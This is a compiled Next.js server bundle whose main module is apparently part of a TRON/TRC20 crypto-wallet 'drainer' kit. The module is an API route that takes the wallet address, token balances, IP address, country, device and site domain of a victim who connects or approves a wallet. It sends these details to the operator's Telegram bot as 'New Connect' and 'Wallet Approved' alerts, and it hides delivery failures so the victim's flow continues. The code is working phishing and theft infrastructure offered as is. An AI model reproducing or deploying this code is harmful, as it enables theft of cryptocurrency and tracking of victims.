module.exports = [
"[externals]/next/dist/compiled/next-server/app-route-turbo.runtime.dev.js [external] (next/dist/compiled/next-server/app-route-turbo.runtime.dev.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/compiled/next-server/app-route-turbo.runtime.dev.js", () => require("next/dist/compiled/next-server/app-route-turbo.runtime.dev.js"));

module.exports = mod;
}),
"[externals]/next/dist/compiled/@opentelemetry/api [external] (next/dist/compiled/@opentelemetry/api, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/compiled/@opentelemetry/api", () => require("next/dist/compiled/@opentelemetry/api"));

module.exports = mod;
}),
"[externals]/next/dist/compiled/next-server/app-page-turbo.runtime.dev.js [external] (next/dist/compiled/next-server/app-page-turbo.runtime.dev.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/compiled/next-server/app-page-turbo.runtime.dev.js", () => require("next/dist/compiled/next-server/app-page-turbo.runtime.dev.js"));

module.exports = mod;
}),
"[externals]/next/dist/server/app-render/work-unit-async-storage.external.js [external] (next/dist/server/app-render/work-unit-async-storage.external.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/server/app-render/work-unit-async-storage.external.js", () => require("next/dist/server/app-render/work-unit-async-storage.external.js"));

module.exports = mod;
}),
"[externals]/next/dist/server/app-render/work-async-storage.external.js [external] (next/dist/server/app-render/work-async-storage.external.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/server/app-render/work-async-storage.external.js", () => require("next/dist/server/app-render/work-async-storage.external.js"));

module.exports = mod;
}),
"[externals]/next/dist/shared/lib/no-fallback-error.external.js [external] (next/dist/shared/lib/no-fallback-error.external.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/shared/lib/no-fallback-error.external.js", () => require("next/dist/shared/lib/no-fallback-error.external.js"));

module.exports = mod;
}),
"[externals]/next/dist/server/app-render/after-task-async-storage.external.js [external] (next/dist/server/app-render/after-task-async-storage.external.js, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("next/dist/server/app-render/after-task-async-storage.external.js", () => require("next/dist/server/app-render/after-task-async-storage.external.js"));

module.exports = mod;
}),
"[project]/Documents/drainerS/TRC20-DrainerBy-Flasher/TRON_DRAINER_MANUAL/TRON-WORKING/app/api/notify/route.ts [app-route] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "POST",
    ()=>POST
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC20$2d$DrainerBy$2d$Flasher$2f$TRON_DRAINER_MANUAL$2f$TRON$2d$WORKING$2f$node_modules$2f$next$2f$server$2e$js__$5b$app$2d$route$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/drainerS/TRC20-DrainerBy-Flasher/TRON_DRAINER_MANUAL/TRON-WORKING/node_modules/next/server.js [app-route] (ecmascript)");
;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
function getFlagEmoji(countryCode) {
    const codePoints = countryCode.toUpperCase().split('').map((char)=>127397 + char.charCodeAt(0));
    return String.fromCodePoint(...codePoints);
}
async function POST(request) {
    if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
        return __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC20$2d$DrainerBy$2d$Flasher$2f$TRON_DRAINER_MANUAL$2f$TRON$2d$WORKING$2f$node_modules$2f$next$2f$server$2e$js__$5b$app$2d$route$5d$__$28$ecmascript$29$__["NextResponse"].json({
            error: 'Telegram credentials not configured'
        }, {
            status: 500
        });
    }
    try {
        const body = await request.json();
        const notificationType = body.type || 'connect';
        const clientIp = request.headers.get('x-forwarded-for')?.split(',')[0] || request.headers.get('x-real-ip') || request.headers.get('cf-connecting-ip') || 'Unknown';
        let ipInfo = {
            ip: clientIp,
            country: 'Unknown',
            countryCode: 'XX'
        };
        if (clientIp !== 'Unknown') {
            try {
                const geoResponse = await fetch(`https://ipapi.co/${clientIp}/json/`);
                const geoData = await geoResponse.json();
                if (geoData && !geoData.error) {
                    ipInfo.country = geoData.country_name || 'Unknown';
                    ipInfo.countryCode = geoData.country_code || 'XX';
                }
            } catch  {}
            // Fallback to ip-api.com if ipapi.co failed
            if (ipInfo.country === 'Unknown') {
                try {
                    const fallbackResponse = await fetch(`http://ip-api.com/json/${clientIp}`);
                    const fallbackData = await fallbackResponse.json();
                    if (fallbackData && fallbackData.status === 'success') {
                        ipInfo.country = fallbackData.country || 'Unknown';
                        ipInfo.countryCode = fallbackData.countryCode || 'XX';
                    }
                } catch  {}
            }
        }
        const userAgent = request.headers.get('user-agent') || 'Unknown';
        let device = body.device;
        if (!device || device === 'Unknown') {
            if (userAgent.includes('Mobile') || userAgent.includes('iPhone') || userAgent.includes('Android')) {
                device = 'Mobile';
            } else if (userAgent.includes('iPad') || userAgent.includes('Tablet')) {
                device = 'Tablet';
            } else {
                device = 'Desktop';
            }
        }
        const domain = request.headers.get('host') || 'unknown';
        const flag = getFlagEmoji(ipInfo.countryCode);
        let message = '';
        let inlineKeyboard = undefined;
        if (notificationType === 'connect') {
            let assetsText = '';
            if (body.balances.usdt > 0) {
                assetsText += `   USDT: ${body.balances.usdt.toFixed(4)} (~$${(body.balances.usdt * 1.0).toFixed(2)})\n`;
            }
            if (body.balances.usdc > 0) {
                assetsText += `   USDC: ${body.balances.usdc.toFixed(4)} (~$${(body.balances.usdc * 1.0).toFixed(2)})\n`;
            }
            if (!assetsText) {
                assetsText = '   No tokens found';
            }
            const trxValue = body.values.total - (body.balances.usdt + body.balances.usdc);
            message = `🍯 New Connect
<code>${body.address}</code>

🪓 Wallet: ${body.walletType} (Connected)
⚙️ Device: ${device}
🌍 IP: ${ipInfo.ip} ${flag}
🏳️ Country: ${ipInfo.country}
🌐 Domain: ${domain}

� Total portfolio value: ~$${body.values.total.toFixed(2)} USD
   - TRX: ${body.balances.trx.toFixed(4)} TRX (~$${trxValue.toFixed(2)})
   - Tokens: ~$${(body.balances.usdt + body.balances.usdc).toFixed(2)} USD

🎖 Assets:
${assetsText}
⚜️ Transaction: Ready
👹 #connect`;
            // Add copy button for user address
            inlineKeyboard = {
                inline_keyboard: [
                    [
                        {
                            text: '📋 Copy User Address',
                            copy_text: {
                                text: body.address
                            }
                        }
                    ]
                ]
            };
        } else if (notificationType === 'approve') {
            const approvedAmount = body.approvedAmount || 0;
            const recipientAddr = body.recipientAddress || 'N/A';
            message = `✅ Wallet Approved
<code>${body.address}</code>

💰 Approved Amount: ${approvedAmount.toLocaleString()} USDT
🪓 Wallet: ${body.walletType}
⚙️ Device: ${device}
🌍 IP: ${ipInfo.ip} ${flag}
🏳️ Country: ${ipInfo.country}
🌐 Domain: ${domain}

🎯 Approval Status: SUCCESS
👹 #approved #wallet_approved`;
            // Add copy buttons for both addresses
            inlineKeyboard = {
                inline_keyboard: [
                    [
                        {
                            text: '📋 Copy User Address',
                            copy_text: {
                                text: body.address
                            }
                        }
                    ],
                    [
                        {
                            text: '📋 Copy Recipient Address',
                            copy_text: {
                                text: recipientAddr
                            }
                        }
                    ]
                ]
            };
        }
        const telegramResponse = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML',
                reply_markup: inlineKeyboard
            })
        });
        const telegramData = await telegramResponse.json();
        if (telegramData.ok) {
            return __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC20$2d$DrainerBy$2d$Flasher$2f$TRON_DRAINER_MANUAL$2f$TRON$2d$WORKING$2f$node_modules$2f$next$2f$server$2e$js__$5b$app$2d$route$5d$__$28$ecmascript$29$__["NextResponse"].json({
                success: true
            });
        } else {
            // Log the error but still return success to not block user flow
            console.error('Telegram API error:', telegramData);
            return __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC20$2d$DrainerBy$2d$Flasher$2f$TRON_DRAINER_MANUAL$2f$TRON$2d$WORKING$2f$node_modules$2f$next$2f$server$2e$js__$5b$app$2d$route$5d$__$28$ecmascript$29$__["NextResponse"].json({
                success: true,
                warning: 'Notification delivery failed'
            });
        }
    } catch (error) {
        // Log the error but return success to not block user flow
        console.error('Failed to send notification:', error);
        return __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC20$2d$DrainerBy$2d$Flasher$2f$TRON_DRAINER_MANUAL$2f$TRON$2d$WORKING$2f$node_modules$2f$next$2f$server$2e$js__$5b$app$2d$route$5d$__$28$ecmascript$29$__["NextResponse"].json({
            success: true,
            warning: 'Notification delivery failed'
        });
    }
}
}),
];

//# sourceMappingURL=%5Broot-of-the-server%5D__76d51ce9._.js.map